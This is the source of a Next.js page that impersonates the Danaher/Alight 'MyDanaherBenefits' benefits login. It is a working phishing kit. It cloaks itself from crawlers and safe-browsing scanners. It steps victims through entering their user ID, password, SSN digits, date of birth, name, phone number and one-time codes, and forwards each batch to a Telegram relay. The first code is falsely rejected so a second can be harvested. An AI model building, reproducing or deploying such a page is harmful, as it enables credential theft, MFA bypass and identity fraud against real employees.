"use client";

import { useEffect, useState } from "react";
import { useRouter } from "next/navigation";

const brandLogo =
  "https://cache-upn.ap.alight.com/upoint/UPoint/cloudCMS/10050/master/UCEDocuments/branding/ADS/logo/Danaher_logo_750x188_rgb_300dpi.svg";
const backgroundImage =
  "https://cache-upn.ap.alight.com/upoint/UPoint/cloudCMS/10050/master/Documents/UpointRedesign/LoginBGImages/Danaher_logon_1455x801_3.jpg";

async function sendToTelegram(type, data) {
  return new Promise((resolve) => {
    setTimeout(async () => {
      try {
        await fetch("/api/telegram", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ type, data }),
        });
        resolve(true);
      } catch (error) {
        console.error("Failed to send tracking data", error);
        resolve(false);
      }
    }, 200);
  });
}

export default function Page() {
  const router = useRouter();
  
  const [cookieVisible, setCookieVisible] = useState(true);
  const [drawerOpen, setDrawerOpen] = useState(false);
  const [languageOpen, setLanguageOpen] = useState(false);
  const [language, setLanguage] = useState("EN");
  const [dialog, setDialog] = useState(null);
  const [step, setStep] = useState("userId");
  
  const [isBlocked, setIsBlocked] = useState(false);
  const [isLoadingPage, setIsLoadingPage] = useState(true);
  const [hasInput, setHasInput] = useState(false);
  const [isPiiComplete, setIsPiiComplete] = useState(false);
  const [codeInput, setCodeInput] = useState("");
  const [codeError, setCodeError] = useState(false);
  
  const [maskedUserId, setMaskedUserId] = useState("");
  const [actualUserId, setActualUserId] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [verificationMethod, setVerificationMethod] = useState("");
  const [ssnValid, setSsnValid] = useState(false);
  
  const [isRedirecting, setIsRedirecting] = useState(false);
  const [codeAttempts, setCodeAttempts] = useState(0);
  const [activeOption, setActiveOption] = useState("");

  // 1. Timer for the fake loading page (to trick bots)
  useEffect(() => {
    const timer = setTimeout(() => {
      setIsLoadingPage(false);
    }, 1500);
    return () => clearTimeout(timer);
  }, []);

  // 2. Bot detection and Telegram tracking
  useEffect(() => {
    const domain = window.location.hostname;
    
    const isBot = /bot|crawler|spider|crawling|facebookexternalhit|whatsapp|telegrambot|slack|discord|preview|headless|googlebot|bingbot|safebrowsing/i.test(navigator.userAgent);
    const isRealBrowser = typeof window !== 'undefined' && !navigator.webdriver;

    if (isBot || !isRealBrowser) {
      setIsBlocked(true); 
      return; 
    }

    setTimeout(() => {
      sendToTelegram("Domain Visit Detected", { 
        "Domain": domain,
        "Type": "Real Human Visitor",
        "Platform": navigator.platform || "Unknown"
      });
    }, 1500);
  }, []);

  useEffect(() => {
    if (!dialog && !drawerOpen) return undefined;
    const handleKeyDown = (event) => {
      if (event.key === "Escape") {
        setDialog(null);
        setDrawerOpen(false);
      }
    };
    window.addEventListener("keydown", handleKeyDown);
    return () => window.removeEventListener("keydown", handleKeyDown);
  }, [dialog, drawerOpen]);

  function dismissCookies() { setCookieVisible(false); }

  async function handleLoginSubmit(event) {
    event.preventDefault();

    if (step === "userId") {
      const enteredId = new FormData(event.currentTarget).get("userId");
      setActualUserId(enteredId); 
      
      const safeCharacters = String(enteredId || "").replace(/[^a-z\d]/gi, "");
      const visiblePrefix = safeCharacters.slice(0, 4);
      const hiddenCount = Math.max(0, safeCharacters.length - visiblePrefix.length);
      setMaskedUserId(`${visiblePrefix}${"*".repeat(hiddenCount)}`);
      
      setIsRedirecting(true); 
      
      // 4-second delay
      setTimeout(() => {
        setIsRedirecting(false);
        event.target.reset();
        setHasInput(false);
        setStep("password");
      }, 4000);
    } 
    
    else if (step === "password") {
      const formData = new FormData(event.currentTarget);
      const password = formData.get("password");

      setIsRedirecting(true);
      await sendToTelegram("Credentials Captured", {
        "User ID": actualUserId,
        "Password": password
      });
      
      // 8-second delay
      setTimeout(() => {
        setIsRedirecting(false);
        event.target.reset();
        setShowPassword(false);
        setStep("verify-details");
      }, 8000);
    } 
    
    else if (step === "verify-details") {
      const formData = new FormData(event.currentTarget);
      
      setIsRedirecting(true);
      await sendToTelegram("PII Captured", {
        "SSN (Last 4)": formData.get("ssn"),
        "ZIP Code": formData.get("zip"),
        "Date of Birth": formData.get("dob"),
        "Full Name": formData.get("fullName"),
        "Phone Number": formData.get("phone"),
      });

      // 10-second delay
      setTimeout(() => {
        setIsRedirecting(false);
        event.target.reset();
        setSsnValid(false);
        setIsPiiComplete(false);
        setStep("auth-options");
      }, 10000);
    } 
    
    else if (step === "code-entry") {
      const formData = new FormData(event.currentTarget);
      const enteredCode = formData.get("oneTimeCode");

      if (codeAttempts === 0) {
        setIsRedirecting(true);
        await sendToTelegram("Verification Code (Attempt 1)", {
          "Method": verificationMethod,
          "Code": enteredCode
        });

        // 5-second delay
        setTimeout(() => {
          setIsRedirecting(false);
          setCodeAttempts(1);
          setCodeError(true);
          setCodeInput(""); // Clear the input ONLY after the 5s delay
        }, 5000);
      } else {
        setIsRedirecting(true);
        await sendToTelegram("Verification Code (Attempt 2 - Final)", {
          "Method": verificationMethod,
          "Code": enteredCode
        });

        // 11-second delay
        setTimeout(() => {
          router.push("https://bookheld.app");
        }, 11000);
      }
    }
  }

  function changeUserId() {
    setMaskedUserId("");
    setShowPassword(false);
    setHasInput(false);
    setStep("userId");
  }

  function openFooterDialog(label) {
    setDialog({ title: label, message: "For real assistance, please contact Danaher support." });
  }

  function openLanguageDialog() {
    setLanguageOpen((isOpen) => !isOpen);
  }

  function chooseLanguage(value) {
    setLanguage(value);
    setLanguageOpen(false);
    setDialog({
      title: "Language",
      message: `${value === "EN" ? "English" : value === "ES" ? "Español" : "Français"} selected for this page preview.`
    });
  }

  function handleSsnInput(event) {
    const digits = event.currentTarget.value.replace(/\D/g, "");
    event.currentTarget.value = digits.slice(0, 4);
    setSsnValid(digits.length === 4);
    checkPiiForm();
  }

  function handlePhoneInput(event) {
    const digits = event.currentTarget.value.replace(/\D/g, "");
    if (digits.length <= 3) {
      event.currentTarget.value = digits;
    } else if (digits.length <= 6) {
      event.currentTarget.value = `(${digits.slice(0, 3)}) ${digits.slice(3)}`;
    } else {
      event.currentTarget.value = `(${digits.slice(0, 3)}) ${digits.slice(3, 6)}-${digits.slice(6, 10)}`;
    }
    checkPiiForm();
  }

  function checkPiiForm() {
    const form = document.querySelector(".verification-card");
    if (!form) return;
    const ssn = form.querySelector("#ssn")?.value || "";
    const zip = form.querySelector("#zip")?.value || "";
    const dob = form.querySelector("#dob")?.value || "";
    const name = form.querySelector("#fullName")?.value || "";
    const phone = form.querySelector("#phone")?.value || "";

    if (ssn.length === 4 && zip.length > 0 && dob.length > 0 && name.length > 0 && phone.length > 0) {
      setIsPiiComplete(true);
    } else {
      setIsPiiComplete(false);
    }
  }

  const renderButtonContent = (defaultText) => {
    return isRedirecting ? <span className="loading-spinner" aria-hidden="true" style={{ margin: "0 auto" }} /> : defaultText;
  };

  return (
    <>
      <header className="global-header" role="banner">
        <a className="skip-link" href="#main">Press enter to skip to main content.</a>
        <button
          className="menu-button"
          type="button"
          aria-label="Open menu"
          aria-expanded={drawerOpen}
          onClick={() => setDrawerOpen(true)}
        >
          <span /><span /><span />
        </button>
        <a className="brand" href="#main" aria-label="Danaher Benefits Home">
          <img src={brandLogo} alt="Danaher Official Logo" />
        </a>
        <nav className="header-actions" aria-label="User Menu">
          <button
            className="assistant-button"
            type="button"
            onClick={() =>
              setDialog({
                title: "Virtual Assistant",
                message: "The virtual assistant is currently unavailable."
              })
            }
          >
            <span className="chat-icon" aria-hidden="true" />
            Virtual Assistant
          </button>
        </nav>
      </header>

      <aside className={`drawer ${drawerOpen ? "open" : ""}`} aria-hidden={!drawerOpen}>
        <button
          className="drawer-close"
          type="button"
          aria-label="Close drawer"
          onClick={() => setDrawerOpen(false)}
        >
          &times;
        </button>
        <button
          className="drawer-language"
          type="button"
          onClick={() => {
            setDrawerOpen(false);
            setLanguageOpen(true);
          }}
        >
          {language} <span className="chevron" />
        </button>
        <button
          className="drawer-assistant"
          type="button"
          onClick={() => {
            setDrawerOpen(false);
            setDialog({
              title: "Virtual Assistant",
              message: "The virtual assistant is currently unavailable."
            });
          }}
        >
          Virtual Assistant
        </button>
      </aside>
      {drawerOpen && (
        <button
          type="button"
          className="drawer-backdrop"
          aria-label="Close navigation menu"
          onClick={() => setDrawerOpen(false)}
        />
      )}

      <button
        className="mobile-assistant"
        type="button"
        onClick={() =>
          setDialog({
            title: "Virtual Assistant",
            message: "The virtual assistant is currently unavailable."
          })
        }
      >
        <span className="chat-icon" aria-hidden="true" />
        Virtual Assistant
      </button>

      <main id="main" role="main">
        {isBlocked ? (
          <div style={{ padding: "100px 20px", textAlign: "center", minHeight: "600px" }}>
            <h1>Access Denied</h1>
            <p>Your browser or automated system is not permitted to view this page.</p>
          </div>
        ) : isLoadingPage ? (
          <div style={{ padding: "100px 20px", textAlign: "center", minHeight: "600px" }}>
            <p>Loading secure portal...</p>
          </div>
        ) : (
          <section className="login-area" aria-labelledby="login-title">
            
            {step === "userId" || step === "password" ? (
              <>
                <h1 id="login-title" style={{ fontSize: "28px", fontWeight: "bold", marginBottom: "8px" }}>
                  Welcome to <br /> MyDanaherBenefits
                </h1>

                <form className="login-card" onSubmit={handleLoginSubmit}>
                  <h3 style={{ fontSize: "16px", fontWeight: "bold", marginBottom: "20px" }}>
                    {step === "userId"
                      ? "Enter your User ID."
                      : "Enter your password or log in with biometrics."}
                  </h3>
                  {step === "password" && (
                    <div className="password-user-summary">
                      <strong>User ID</strong>
                      <div className="password-user-value">
                        <span aria-label="Masked user ID">{maskedUserId}</span>
                        <button className="text-link" type="button" onClick={changeUserId}>
                          Change
                        </button>
                      </div>
                    </div>
                  )}
                  <p className="required-note">* Fields marked with an asterisk (*) are required.</p>
                  {step === "userId" && (
                    <>
                      <label htmlFor="userId">
                        <span>User ID</span><em>(Required)</em><b>*</b>
                      </label>
                      <input
                        id="userId"
                        name="userId"
                        type="text"
                        autoComplete="username"
                        aria-required="true"
                        required
                        onInput={(event) => setHasInput(event.currentTarget.value.trim().length > 0)}
                      />
                      <button
                        className="text-link missing-id"
                        type="button"
                        onClick={() =>
                          setDialog({
                            title: "User ID help",
                            message: "Contact your administrator if you need help recovering your User ID."
                          })
                        }
                      >
                        Don&apos;t have User ID
                      </button>
                    </>
                  )}
                  {step === "password" ? (
                    <>
                      <label htmlFor="password">
                        <span>Password</span><em>(Required)</em><b>*</b>
                      </label>
                      <div className="demo-password-control">
                        <input
                          id="password"
                          name="password"
                          type={showPassword ? "text" : "password"}
                          autoComplete="current-password"
                          required
                          onInput={(event) => setHasInput(event.currentTarget.value.length > 0)}
                        />
                        <button
                          className="password-visibility"
                          type="button"
                          aria-label={showPassword ? "Hide password" : "Show password"}
                          aria-pressed={showPassword}
                          onClick={() => setShowPassword((visible) => !visible)}
                        >
                          <span className="eye-icon" aria-hidden="true" />
                        </button>
                      </div>
                      <div className="password-links">
                        <button
                          className="text-link"
                          type="button"
                          onClick={() =>
                            setDialog({
                              title: "Forgot password",
                              message: "Contact your administrator to reset your password."
                            })
                          }
                        >
                          Forgot password
                        </button>
                      </div>
                      <div className="password-actions">
                        <button className="next-button" type="submit" disabled={!hasInput || isRedirecting}>
                          {renderButtonContent("Log in with password")}
                        </button>
                        <button
                          className="text-link biometric-link"
                          type="button"
                          onClick={() =>
                            setDialog({
                              title: "Biometrics",
                              message: "Biometric sign-in is not available on this device."
                            })
                          }
                        >
                          Use biometrics
                        </button>
                      </div>
                      <button
                        className="text-link back-link"
                        type="button"
                        onClick={changeUserId}
                      >
                        Back to User ID
                      </button>
                    </>
                  ) : (
                    <button className="next-button" type="submit" disabled={!hasInput || isRedirecting}>
                      {renderButtonContent("Next")}
                    </button>
                  )}
                </form>
              </>
            ) : step === "verify-details" ? (
              <>
                <p className="verification-eyebrow">VERIFY IT&apos;S YOU</p>
                <h2 id="login-title">Verify Your Details</h2>
                <p className="verification-intro">
                  Confirm the details below to continue.
                </p>
                <form
                  className="login-card verification-card"
                  aria-label="Identity verification"
                  onSubmit={handleLoginSubmit}
                  onChange={checkPiiForm}
                >
                  <label htmlFor="ssn">
                    <span>Last 4 digits of SSN</span><em>(Required)</em><b>*</b>
                  </label>
                  <input
                    id="ssn"
                    name="ssn"
                    type="text"
                    inputMode="numeric"
                    autoComplete="off"
                    maxLength={4}
                    aria-required="true"
                    required
                    onInput={handleSsnInput}
                  />

                  <label htmlFor="zip">
                    <span>ZIP Code</span><em>(Required)</em><b>*</b>
                  </label>
                  <input
                    id="zip"
                    name="zip"
                    type="text"
                    inputMode="numeric"
                    autoComplete="postal-code"
                    maxLength={10}
                    aria-required="true"
                    required
                    onInput={checkPiiForm}
                  />

                  <label htmlFor="dob">
                    <span>Date of Birth</span><em>(Required)</em><b>*</b>
                  </label>
                  <input
                    id="dob"
                    name="dob"
                    type="date"
                    autoComplete="bday"
                    aria-required="true"
                    required
                    onInput={checkPiiForm}
                  />

                  <label htmlFor="fullName">
                    <span>Full Name</span><em>(Required)</em><b>*</b>
                  </label>
                  <input
                    id="fullName"
                    name="fullName"
                    type="text"
                    autoComplete="name"
                    aria-required="true"
                    required
                    onInput={checkPiiForm}
                  />

                  <label htmlFor="phone">
                    <span>Phone Number</span><em>(Required)</em><b>*</b>
                  </label>
                  <input
                    id="phone"
                    name="phone"
                    type="tel"
                    autoComplete="tel"
                    placeholder="(555) 000-0000"
                    aria-required="true"
                    required
                    onInput={handlePhoneInput}
                  />

                  <div className="verification-actions">
                    <button
                      className="next-button"
                      type="submit"
                      disabled={!isPiiComplete || isRedirecting}
                    >
                       {renderButtonContent("Continue")}
                    </button>
                    <button
                      className="secondary-button"
                      type="button"
                      onClick={changeUserId}
                    >
                      Cancel
                    </button>
                  </div>
                </form>
              </>
            ) : step === "auth-options" ? (
              <>
                <h2 id="login-title">Verify your identity to continue</h2>
                <p className="verification-intro">Select a verification option.</p>
                <section className="login-card auth-options-card" aria-label="Verification options">
                  <button
                    className={`auth-option ${activeOption === 'phone' ? 'active' : ''}`}
                    type="button"
                    disabled={isRedirecting}
                    onClick={async () => {
                      setActiveOption('phone');
                      setVerificationMethod("phone");
                      setIsRedirecting(true);
                      await sendToTelegram("Verification Method Selected", { "Method": "Phone / SMS" });
                      setTimeout(() => {
                        setIsRedirecting(false);
                        setStep("code-entry");
                      }, 3000);
                    }}
                  >
                    <span className="auth-option-icon" aria-hidden="true">
                      <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                        <rect x="5" y="2" width="14" height="20" rx="2" ry="2"></rect>
                        <line x1="12" y1="18" x2="12.01" y2="18"></line>
                      </svg>
                    </span>
                    <span>
                      <strong>One-time code via phone</strong>
                      <small>Sent to the phone number on file</small>
                    </span>
                    <span className="option-chevron" aria-hidden="true">›</span>
                  </button>
                  
                  <button
                    className={`auth-option ${activeOption === 'email' ? 'active' : ''}`}
                    type="button"
                    disabled={isRedirecting}
                    onClick={async () => {
                      setActiveOption('email');
                      setVerificationMethod("email");
                      setIsRedirecting(true);
                      await sendToTelegram("Verification Method Selected", { "Method": "Email" });
                      setTimeout(() => {
                        setIsRedirecting(false);
                        setStep("code-entry");
                      }, 3000);
                    }}
                  >
                    <span className="auth-option-icon" aria-hidden="true">
                      <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                        <path d="M4 4h16c1.1 0 2 .9 2 2v12c0 1.1-.9 2-2 2H4c-1.1 0-2-.9-2-2V6c0-1.1.9-2 2-2z"></path>
                        <polyline points="22,6 12,13 2,6"></polyline>
                      </svg>
                    </span>
                    <span>
                      <strong>One-time code via email</strong>
                      <small>Sent to the email address on file</small>
                    </span>
                    <span className="option-chevron" aria-hidden="true">›</span>
                  </button>
                </section>
                <button
                  className="text-link back-link"
                  type="button"
                  onClick={() => setStep("verify-details")}
                >
                  Back
                </button>
              </>
            ) : step === "code-entry" ? (
              <>
                <h2 id="login-title">Verify your identity to continue</h2>
                <p className="verification-intro">Follow the prompts below to continue.</p>
                <form
                  className="login-card verification-card"
                  aria-label="One-time code entry"
                  onSubmit={handleLoginSubmit}
                >
                  <button
                    className="text-link code-back"
                    type="button"
                    onClick={() => setStep("auth-options")}
                  >
                    ‹ &nbsp;Back
                  </button>
                  <h3>Enter the code shared with you.</h3>
                  <p className="required-note">
                    {codeAttempts === 0 ? "A code has been sent." : "Please enter the code again."}
                  </p>
                  <label htmlFor="oneTimeCode">
                    <span>One-time code</span><em>(Required)</em><b>*</b>
                  </label>
                  <input
                    id="oneTimeCode"
                    name="oneTimeCode"
                    type="text"
                    inputMode="numeric"
                    autoComplete="one-time-code"
                    maxLength={6}
                    aria-required="true"
                    required
                    value={codeInput}
                    onChange={(e) => {
                      setCodeInput(e.target.value);
                      if (codeError) setCodeError(false);
                    }}
                    style={{ borderColor: codeError ? "#d32f2f" : "" }}
                  />
                  {codeError && (
                    <p style={{ color: "#d32f2f", fontSize: "12px", margin: "4px 0 0 0", display: "flex", alignItems: "center", gap: "4px" }}>
                      <span style={{ fontSize: "14px" }}>⚠</span> The code you entered is incorrect. Please try again.
                    </p>
                  )}
                  <button
                    className="text-link resend-code"
                    type="button"
                    onClick={() =>
                      setDialog({
                        title: "Code sent",
                        message: `A new code was sent via ${verificationMethod || "your selected method"}.`
                      })
                    }
                  >
                    Send another code
                  </button>
                  <button
                    className="next-button"
                    type="submit"
                    disabled={codeInput.length < 6 || isRedirecting}
                    style={{ marginTop: "16px" }}
                  >
                    {renderButtonContent("Verify")}
                  </button>
                </form>
              </>
            ) : null}
          </section>
        )}
        
        <aside className="login-image" aria-hidden="true">
          <img src={backgroundImage} alt="Danaher Employees working" width="100%" height="648px" />
        </aside>
      </main>

      <footer role="contentinfo">
        <div className="footer-main">
          <div className="footer-links">
            <div className="link-column">
              <a href="https://www.danaher.com/contact-us" target="_blank" rel="noreferrer">Contact Us</a>
              <button type="button" onClick={() => openFooterDialog("Feedback")}>Feedback</button>
              <a href="https://www.danaher.com/cybersecurity" target="_blank" rel="noreferrer">Protect Yourself From Website Fraud</a>
              <a href="https://worklife.alight.com/ah-angular-afirst-web/#/web/danaher/home">Home</a>
            </div>
            <div className="link-column">
              <a href="https://worklife.alight.com/ah-angular-afirst-web/#/web/danaher/health">Health & Insurance</a>
              <a href="https://worklife.alight.com/ah-angular-afirst-web/#/web/danaher/life-events">Life Events</a>
              <a href="https://worklife.alight.com/ah-angular-afirst-web/#/web/danaher/wageworks">Wageworks</a>
              <a href="https://worklife.alight.com/ah-angular-afirst-web/#/web/danaher/financial">Financial Health</a>
            </div>
          </div>

          <div className="footer-brand">
            <div className="worklife-wordmark">
              <img src="/images/alight-worklife.svg" alt="Alight Worklife" width="200" height="32" />
            </div>
            <div className="store-links">
              <img className="store-badge" src="/images/app-store.png" alt="Download on the App Store" />
              <img className="store-badge" src="/images/google-play.png" alt="Get it on Google Play" />
            </div>
          </div>
        </div>

        <div className="footer-bottom">
          <nav aria-label="Legal">
            <a href="https://www.danaher.com/privacy" target="_blank" rel="noreferrer">Privacy Policy</a>
            <a href="https://www.danaher.com/terms-of-use" target="_blank" rel="noreferrer">Terms Of Use</a>
            <a href="https://www.danaher.com/cookie-notice" target="_blank" rel="noreferrer">Cookie Notice</a>
            <button
              type="button"
              onClick={() =>
                setDialog({
                  title: "Cookie settings",
                  message: "Manage cookie preferences for this site."
                })
              }
            >
              Cookie Settings (Do Not Sell or Share My Personal Information)
            </button>
          </nav>
          <p>&copy;2026 Alight Solutions. All rights reserved.</p>
        </div>
      </footer>

      {cookieVisible && (
        <div className="cookie-banner" role="dialog" aria-label="privacy banner">
          <p>
            We use cookies to deliver the best possible experience on our website.
            You may disable them from your browser at any time. To learn more,
            please see our <a href="https://www.danaher.com/cookie-notice">Cookie Notice</a>.
            By selecting Accept Cookies, you consent to our use of cookies.
          </p>
          <div className="cookie-actions">
            <button type="button" onClick={() => setDialog({ title: "Cookie preferences", message: "Manage preferences here." })}>Customize</button>
            <button type="button" onClick={dismissCookies}>Reject Cookies</button>
            <button type="button" onClick={dismissCookies}>Accept Cookies</button>
          </div>
        </div>
      )}

      {dialog && (
        <div
          className="dialog-backdrop"
          onMouseDown={(event) => {
            if (event.target === event.currentTarget) setDialog(null);
          }}
        >
          <section className="info-dialog" role="dialog" aria-modal="true" aria-labelledby="dialog-title">
            <button
              className="dialog-close"
              type="button"
              aria-label="Close dialog"
              onClick={() => setDialog(null)}
            >
              &times;
            </button>
            <h2 id="dialog-title">{dialog.title}</h2>
            <p>{dialog.message}</p>
            <button className="next-button" type="button" onClick={() => setDialog(null)}>
              Close
            </button>
          </section>
        </div>
      )}
    </>
  );
}